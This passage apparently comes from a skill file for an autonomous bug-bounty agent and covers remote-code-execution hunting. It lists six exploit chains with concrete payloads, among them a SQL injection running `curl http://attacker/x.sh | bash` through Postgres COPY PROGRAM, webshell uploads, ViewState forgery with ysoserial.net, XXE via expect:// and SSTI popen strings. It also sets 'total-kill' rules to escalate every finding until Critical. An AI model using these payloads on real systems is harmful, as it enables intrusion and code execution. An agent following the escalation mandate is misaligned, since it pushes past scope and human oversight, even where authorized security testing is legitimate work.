- **C.** Confirm the privilege first: `COPY ... FROM PROGRAM` needs superuser or `pg_execute_server_program` (PG11+); RDS and Cloud SQL restrict it and the master user is not superuser. Run `SELECT current_setting('is_superuser');` and check `pg_execute_server_program` before claiming RCE. Then stack `'; COPY users FROM PROGRAM 'curl http://attacker/x.sh | bash'; --` → Postgres shells out to `/bin/sh -c <attacker command>` → RCE as `postgres` user.
- **Impact:** RCE as the database user, which on managed Postgres frequently has IAM credentials and direct access to other AWS resources.
- **Real shape:** Multiple H1 disclosures 2020-2024 across SaaS apps backed by Postgres. Cross-refs `hunt-sqli` Disclosed Report Citation #12 and root cause discussion of `FILE`/`xp_cmdshell` privileges.

### Chain 3 — Image Upload + Path Traversal in Filename + Misconfigured MIME Serving → Webshell

- **A.** File upload accepts images (`image/png`, `image/jpeg`). The server saves with the user-supplied filename or only validates Content-Type, not actual content.
- **B.** Upload a `.aspx`/`.jsp`/`.php` file with the correct image magic-bytes (`GIF89a` + PHP after) and a filename containing `../` to write outside the upload directory into the web-root (`../../../public/webshell.php`).
- **C.** Request `https://target/webshell.php?cmd=id` — server's PHP/ASP.NET handler runs the script regardless of extension policy because the path doesn't pass through the upload-dir filter.
- **Impact:** Unauthenticated or low-priv attacker gets webshell on the application server with the web-server's process privileges.
- **Real shape:** Multiple disclosed H1 cases on legacy upload handlers; canonical pre-2020 RCE class. Pairs with `hunt-file-upload` (upload bypass table) and `security-arsenal` path-traversal patterns.

### Chain 4 — Prototype Pollution + Lodash/Mongoose Gadget Chain → `child_process.spawn` → Node RCE

- **A.** Identify prototype pollution sink — JSON merge / Object.assign / lodash `_.merge` / Node `Object.create` chain receiving attacker JSON.
- **B.** Pollute `Object.prototype.shell` to `true` OR `Object.prototype.env.NODE_OPTIONS` to `--require ./malicious.js`. The polluted prototype reaches a downstream `child_process.spawn` or `vm.runInThisContext`.
- **C.** Sink executes with attacker-controlled shell/env → attacker code runs in Node.js process context with full access to environment variables, AWS metadata, internal services.
- **Impact:** Server-side JS execution from a JSON POST. Common in Express apps using `body-parser` + `lodash.merge` for config-merging.
- **Real shape:** `lodash.merge` CVE-2018-16487, CVE-2019-10744, CVE-2020-8203; `mongoose` CVE-2024-53900 (cross-refs `hunt-sqli` Disclosed Report Citation #10 — same gadget family reaches Mongo `$where` instead of process).

### Chain 5 — Unencrypted ViewState + Recovered MachineKey → ASP.NET Deserialization → RCE (ToolShell class)

- **A.** Identify an ASP.NET endpoint where `__VIEWSTATEENCRYPTED=""` (ViewState is signed but not encrypted). Confirm via Burp / curl on form-bearing pages.
- **B.** Recover the `<machineKey>` validationKey — via config leak (`/web.config` accessible), via subdomain takeover of a sibling app sharing the key, or via the CVE-2025-53771 ToolShell exploit chain that exfils the key on Subscription Edition.
- **C.** Forge a ViewState using `ysoserial.net --plugin=ViewState --validationkey=<key>` with a `TypeConfuseDelegate` / `WindowsIdentity` payload. Submit to the endpoint. ASP.NET deserialises into a method-call gadget chain ending in `Process.Start` → RCE as the worker-process identity.
- **Impact:** Full RCE on the IIS web front-end with whatever the AppPool identity grants — often `NETWORK SERVICE` (with SharePoint farm-account access) or higher.
- **Real shape:** CVE-2025-53770 / 53771 ToolShell (July 2025 emergency advisory); SP2013 unpatched-by-EoL exposure. Cross-refs `hunt-sharepoint` ToolShell precondition chain and `hunt-aspnet` ViewState dual-parser anti-pattern.

### Chain 6 — XXE + PHP `expect://` Stream Wrapper → Direct RCE on Legacy PHP

- **A.** XXE confirmed via OOB DTD callback (`<!ENTITY % x SYSTEM "http://attacker/dtd">`).
- **B.** Target runs PHP with the `expect` extension enabled (rare in 2026, but still present on legacy hosts and some shared-hosting providers).
- **C.** Send `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>` — PHP's stream wrapper executes `id` through expect → output returned in entity expansion or via OOB.
- **Impact:** RCE as the PHP/web-server user without needing a separate upload or SQLi primitive.
- **Real shape:** Rockstar Games emblem editor XXE H1 #347139 (2018, $1,500); Adobe Commerce CosmicSting CVE-2024-34102 (XXE → RCE via crypt-key exfil). Cross-refs `hunt-xxe` Disclosed Report Citation #7 and #10.

### Operator-level pattern

Every modern RCE chain has two halves: **the bytes get there** (SSRF, SQLi, upload, prototype-pollution, ViewState, XXE) and **the bytes get interpreted** (lambda invoke, COPY PROGRAM, webshell handler, child_process.spawn, deserializer gadget, expect://). Hunt for the first half; the second is usually one of the six above. If your first-half primitive doesn't compose with any of these — pause before submitting. "Could lead to RCE" is Low/Medium; "RCE demonstrated end-to-end" is Critical.

Cross-references:
- `hunt-ssrf` — Chain 1
- `hunt-sqli` — Chain 2
- `hunt-file-upload` — Chain 3
- `hunt-api-misconfig` (proto-pollution) — Chain 4
- `hunt-sharepoint` + `hunt-aspnet` — Chain 5
- `hunt-xxe` — Chain 6

---

## Related Skills & Chains

- **`hunt-ssti`** — Template engines that hit `eval()`/`exec()`/`os.system()` are RCE hiding behind a render call. Chain primitive: Jinja2 `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` reflected in email-template preview → unauthenticated RCE as the worker process.
- **`hunt-file-upload`** — File-write primitives become RCE when the upload directory is web-served, processed by a deserializer, or loaded by a `.htaccess`/`web.config`. Chain primitive: SVG/PHP polyglot bypasses MIME check → direct `GET /uploads/shell.php?cmd=id` → RCE; or DOCX with `phar://` stream wrapper → PHP object deserialization → RCE.
- **`hunt-ssrf`** — When the RCE primitive lives on an internal-only endpoint (admin console, internal Redis, Jenkins script-console), gate it through an SSRF. Chain primitive: external SSRF → `http://127.0.0.1:8080/manage/scriptText` (Jenkins/Tomcat) → Groovy `Runtime.exec` → RCE; or SSRF → `gopher://redis:6379` write to crontab → RCE.
- **`hunt-aspnet`** — ASP.NET ViewState deserialization is a giant RCE class behind a known `__VIEWSTATE` parameter. Chain primitive: machineKey recovery (or leaked `<machineKey>` from `web.config` disclosure) → `ysoserial.net -p ViewState -g TypeConfuseDelegate` → RCE as `IIS APPPOOL\<name>`.
- **`security-arsenal`** — Reach for the deserialization payload tree (ysoserial Java gadget chains, ysoserial.net for .NET ViewState/BinaryFormatter, Python pickle `__reduce__`, Ruby Marshal, PHP `phar://` metadata, Node `node-serialize` IIFE) the moment you have a sink that accepts serialized bytes.
- **`triage-validation`** — Apply the Pre-Severity Gate before claiming Critical. A "blind RCE" that turns out to be file-write-only with no execution path is not RCE; a sandboxed eval that can't reach `os` is at best Medium SSTI. Prove `whoami`/OOB DNS callback with a unique marker before writing the report.
<!-- upstream-body:end -->

## EVIDENCE AND FALSE-POSITIVE DISCIPLINE

1. **A finding is a request and a response and a control.** Without the control that rules out the benign explanation, it is a hypothesis.
2. **Label the evidence.** OBSERVED, DERIVED, INFERRED, HYPOTHESIS. Never let an inference inherit the label of an observation.
3. **A 200 is not success.** Parse the body. An error body, a silent discard or an empty list is a failure, and many APIs return 200 with all three.
4. **Minimum proof.** One record plus a count, never a bulk extract, never another tenant's data beyond what proves the class.
5. **No impact, no finding.** If it cannot chain to an asset and cannot demonstrate a consequence, it is a note, and notes do not go in the report.

## INPUTS — collect before you test

This class is not testable from a payload list alone. Gather the material first; a test without it is a guess. Shared map: `docs/FEEDERS.md`.

| Source | Take | Why |
|---|---|---|
| engine state | `state/params.txt`, `urls/`, `mine/` | the injectable parameter surface |
| vault | `Overview.md`, prior injection findings, `Chains/` | what was tried and what fired |
| JS and source | handlers, route tables, bundles with source maps | where the value is consumed |
| error bodies | full stack traces, verbose errors, DB/ORM hints | the parser and the engine |
| historical sweep | `state/historical/leads.jsonl`, `historical/artex/urls.clean.txt` | archived upload, export, log and converter routes |
| Obsidian hub | `Targets/<t>/Findings`, `Leads`, `Chains`, `Evidence`, `Research` | durable leads, prior writes and dead ends |
| file-write queue | `state/rce/leads.jsonl` from `scripts/rce_leads.py` | every path, filename, extension, upload and export candidate |
| upload and export surface | multipart routes, stored filenames, served URLs, report and backup jobs | the write primitive and its consumer |
| consumer map | webroot, `.user.ini`, cron, SSH, template cache, session, queue, CI | who executes or reads the written path |
| WAF notes | blocked payload log | which filter shape is already known |

If a row is empty, that is the finding: write the gap in the ledger and route it. The vault already knows part of this; read `Targets/<t>/Overview.md` before the bundle, and write the result back through `obsidian-memory` so the next session starts from context, not from zero.

## FINDING HANDOFF PIPELINE (mandatory)

A file-write lead that reaches code execution, a secret read or a privileged parse is an RCE finding. It must not stay in this skill.

When a lead becomes a finding:

1. Append the finding to `state/rce/findings.jsonl` with the write request, read-back or execution, the control, the consumer and the impact.
2. Load `escalation-on-landing` first. The primitive is a landing, not a ceiling. Escalate until P1 is proven, two different-premise negatives are recorded, or a hard gate is named.
3. Load `verification-gate`. No report moves without the request, the response, the control and the PoE level.
4. Load `report-director`. It writes the base report and hands the bundle to the platform and gate pipeline.
5. `report-lifecycle` moves the bundle through ready, submitted/open and submitted/decided; the operator files.

A finding that stays in `hunt-rce` without one of these transitions is a process defect. Record the handoff in `state/rce/handoff/<finding-id>.json` with `next_skill`, `reason`, `evidence` and `ts`.

## IRON RULES
1. Confirm the class is genuinely in scope and reachable before deep testing.
2. Prove with a request/response and a negative control, never a lone 200.
3. Mutate one axis at a time so the delta is attributable.
4. Capture the exact request/response (Burp/raw) and cite it as evidence.
5. Record a negative result with what was ruled out, not just "no".
6. Escalate or park the lead; never leave it only in chat.

## DEPTH CONTRACT
- **L1** identify the surface -> **L2** confirm the class is reachable -> **L3** exploit one axis -> **L4** vary actor/state/param -> **L5** confirm impact -> **L6** escalate or park.
- Exhaustion: every variant tried, signal classified, or bounded with the blocker recorded.
## GATES
| Gate | Signal | Action |
|---|---|---|
| A | class not reachable on this surface | record negative, move to next surface |
| B | one payload works | vary the axis, don't stop |
| C | confirmed impact | route `escalation-on-landing`, then chain |
| D | no signal after variants | park with bound |
| E | chained result | `chain-hunt`, `total-kill` |
## OUTPUT
```
state/tests/hunt-rce/results.jsonl   typed rows (surface,test,result,confidence,next_skill)
state/tests/hunt-rce/raw/            request/response captures
```

## ROUTING AND BOUNDARY

**This skill owns:** the rce class, and the tests that prove it.

**It does not perform escalation, proof or report authoring itself.** It makes those steps mandatory: every confirmed write→execution finding leaves through the pipeline below in order, not as an optional suggestion.

| If you need | Load |
|---|---|
| a write became a finding | `escalation-on-landing` (mandatory first) |
| the payload will not land | `exploit-completion` |
| the same shape should be checked elsewhere | `hunt-variant` |
| two findings should combine | `chain-hunt` |
| it needs formal proof | `verification-gate` (mandatory before report) |
| the proven finding needs a report | `report-director` |
| the report needs a bundle state | `report-lifecycle` |
| the campaign needs one path to an asset | `total-kill` |
| too many weak leads to rank | `impact-first` |
| archived or historical write candidates | `historical-sweep` |
| the lead set must come from the vault graph | `obsidian-memory` |
| the write starts at an upload | `hunt-file-upload` |
| a log or session file must be included | `hunt-lfi` |
| a template or cache write must compile | `hunt-ssti` |
| a queue or session payload must deserialize | `hunt-deserialization` |
| the write path is one hop to an asset | `total-kill` |
| something untested is suspected | `what-did-imiss` |

## AGGRESSION HOOK

A true statement is a waypoint, not a result. An SQL boolean is a waypoint to auth bypass or data. A `7*7` is a waypoint to engine fingerprint, config read, then command execution. A file read is a waypoint to log poisoning, wrapper chains and credentials. Push until the class reaches an asset, or record the exact bar that stops it.

**Escalation handoff:** on any confirmed result, load `escalation-on-landing` and open a ledger row before anything else. If the campaign needs a single path to an asset rather than another finding, load `total-kill`.

**Planner output:** `state/rce/leads.jsonl` (file-write candidates) and `state/rce/attempts.jsonl` (one row per premise tested: `lead`, `premise`, `test`, `result`, `next_skill`).
**Hub rows:** `state/tests/hunt-rce/results.jsonl` — one row per test with `surface`, `test`, `result`, `confidence`, `next_skill` (feeds AIYZEN-HUB).


## CONFIRMATION (hard)

A finding is `confirmed` only when all three exist in the same step: the request and response in `raw/`, the `evidence:` path, and a dedup verdict (`distinct | same-root-cause | duplicate`). Otherwise it stays a lead.

## HANDOFF (mandatory)

1. **Hub / Obsidian (auto-synced)** - the hub must reflect this skill's result before you yield. Run `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/skill_sync.py --target <t>` (the `vault-autosync` plugin also runs it on stop/session-idle, so it updates without being told). It writes the node to [[Work Hub]] and [[Targets/<target>/...]] with provenance (source + evidence). If a run ends without this, the NEXT skill's start gate `vault_guard.py` fails with an ERROR and a HINT to run skill_sync.
2. **AIYZEN-HUB (auto: full VAULT-TREE feed, ALL backends)** - before yielding run `aiyzen-hub feed <t>` (fallback `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/hub_all.py --target <t>`). It aggregates this skill's output into `state/leads.jsonl` + [[Targets/<target>/Leads Hub]] and mirrors the FULL vault TREE (dirs + every note) to EVERY hub: PRIMARY = Obsidian vault + SilverBullet desktop (space = same vault, zero-copy) + SilverBullet web mirror; MIRRORS = SiYuan doc tree, Trilium tree; plus Neo4j ingest+paths, hub app, HackMap - so each one can build its own nodes and interconnect. The feed is IDEMPOTENT: it reuses the existing notebook/parent/note set and rebuilds children, never appends duplicates. Every 5 test rounds the loop re-runs it. No lead stays only in chat.
**MANDATORY on every run (any session, after any restart):** DISK-FIRST - write `state/tests/<skill>/report.md` + `report.json` + `raw/` BEFORE feeding; every download goes to disk. LOOP - in a category loop call `category_loop.py next/advance`; a silent/failed subagent = round zero (rerun on another free model). MONITOR - after each landing run `loop_monitor.py --target <t>` (exit 1 = anomaly + hint) and `lead_categorizer.py --target <t>` for new leads. DIRECTION - persist every verdict/gate/next lever with `direction_note.py --target <t> "<note>"` (vault Direction.md) and link leads via `--lead <id>`. ESCALATE - total-kill standard: keep every finding open until Critical/P1; Medium/Low are unfinished. A close needs two different-premise loops + a named gate; quality over quantity (one proven Critical over ten Mediums); set `total_kill: true` in findings.jsonl only when proven; log every attempt with `escalation_log.py` (premise/test/result/gate) or it did not happen. TOP - read `Brain/TOP.md` (or `hub_store.py --top`) first: ranked findings, escalation gaps, chains, coverage; ADVISOR - operator-invoked only: run `aiyzen advisor --project <task dir>` when the operator asks, then consume its .json actionable_leads; never auto-launch or daemonize it. SUBQ COUNCIL - the hourly subq-council tick (Savant 1.4 full-snapshot survey + Snap 1.3 top-10 decision) reads this handoff's hub/brain/state; on the operator's `subq tick` or the hourly automation run `scripts/subq_sync.py --project <dir>` (no-op when the snapshot hash is unchanged, `--now` forces). BRAIN - run `hub_feeder.py --target <t> --ensure` (starts the background DB feeder) then `--once` to sync now; the per-project DB lives inside the vault (`<vault>/Brain/hub.kuzu` + `hub.duckdb`) and auto-derives findings, escalation gaps, blast radius, chain candidates, coverage gaps and what-did-i-miss notes.
3. **Next owner** - `escalation-on-landing` has FULL read access to the whole campaign directory (`state/`, `urls/`, `mine/`, `recon/`, `findings/`, `audit/`, evidence) AND the AIYZEN-HUB state (`state/leads.jsonl`, `state/lead_graph.json`, `state/neo4j_paths.json`, [[Targets/<target>/Leads Hub]]) before it starts - never a slice. Fallback owner is `campaign-autopilot` if the primary cannot run; route on the typed row (`next_skill`).
